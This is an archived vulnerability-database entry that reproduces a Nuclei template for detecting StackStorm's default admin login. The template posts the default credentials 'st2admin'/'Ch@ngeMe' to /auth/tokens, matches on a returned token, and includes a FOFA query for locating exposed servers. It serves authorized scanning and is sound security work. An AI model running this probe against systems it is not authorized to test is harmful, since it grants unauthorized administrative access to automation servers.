---
title: 'stackstorm-default-login: StackStorm Default Login'
cve: ''
severity: 高危
type: ''
vendor: stackstorm
product: StackStorm Default Login
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/stackstorm/stackstorm-default-login.yaml
biupoc_url: https://poc.biu.life/ti/lxlW6Jx7wWdVZwYxvf48diRkEUXQSco6ohqTpVc4AlJnQVO7O7jJpt6ayleb6DUqoTkVbOVqdbvSMH6oZWXR
references:
- https://docs.stackstorm.com/authentication.html
- https://docs.stackstorm.com/start.html
- https://nuclei-templates.com/vulnerability/dast/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/stackstorm/stackstorm-default-login.yaml
- https://www.joesandbox.com/analysis/660853/0/html
- https://stackstorm.com/2021/03/10/stackstorm-v3-4-1-security-fix/
- https://emc.extremenetworks.com/content/stackstorm/docs/st2_authentication.htm
- https://forum.stackstorm.com/t/i-cant-go-beyond-the-login-page/914.html
- https://github.com/StackStorm/st2/discussions/5577
- https://docs.stackstorm.com/install/common/configure_authentication.html
---

# stackstorm-default-login: StackStorm Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/lxlW6Jx7wWdVZwYxvf48diRkEUXQSco6ohqTpVc4AlJnQVO7O7jJpt6ayleb6DUqoTkVbOVqdbvSMH6oZWXR) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：StackStorm Default Login
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

A StackStorm default admin login was discovered.fofa: app="stackstorm"

## PoC

```yaml
id: stackstorm-default-login

info:
  name: StackStorm Default Login
  author: PaperPen
  severity: high
  description: A StackStorm default admin login was discovered.
  reference:
    - https://github.com/StackStorm/st2-docker
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
    cpe: cpe:2.3:a:stackstorm:stackstorm:*:*:*:*:*:*:*:*
  metadata:
    max-request: 1
    fofa-query: app="stackstorm"
    product: stackstorm
    vendor: stackstorm
  tags: stackstorm,default-login,vuln

http:
  - raw:
      - |
        POST /auth/tokens HTTP/1.1
        Host: {{BaseURL}}
        Content-Type: application/json
        Authorization: Basic {{base64(username + ':' + password)}}

    attack: pitchfork
    payloads:
      username:
        - st2admin
      password:
        - Ch@ngeMe

    matchers-condition: and
    matchers:
      - type: word
        words:
          - '"user":'
          - '"token":'
          - '"expiry":'
        condition: and

      - type: status
        status:
          - 201
# digest: 4b0a00483046022100b87f1772811b4808d6bd2e297fa5e64e16fdcd5734a33f84d79325262e22f2b3022100f9318d4a0a0f0ab021149a0751234e08b89bebcb05174fb0d03bbb3c3a82a2fb:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_stackstorm-default-login-stackstorm-default-login.yaml`](../../pocs/2025/2025_stackstorm-default-login-stackstorm-default-login.yaml)


## 参考链接

- https://docs.stackstorm.com/authentication.html
- https://docs.stackstorm.com/start.html
- https://nuclei-templates.com/vulnerability/dast/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/stackstorm/stackstorm-default-login.yaml
- https://www.joesandbox.com/analysis/660853/0/html
- https://stackstorm.com/2021/03/10/stackstorm-v3-4-1-security-fix/
- https://emc.extremenetworks.com/content/stackstorm/docs/st2_authentication.htm
- https://forum.stackstorm.com/t/i-cant-go-beyond-the-login-page/914.html
- https://github.com/StackStorm/st2/discussions/5577
- https://docs.stackstorm.com/install/common/configure_authentication.html
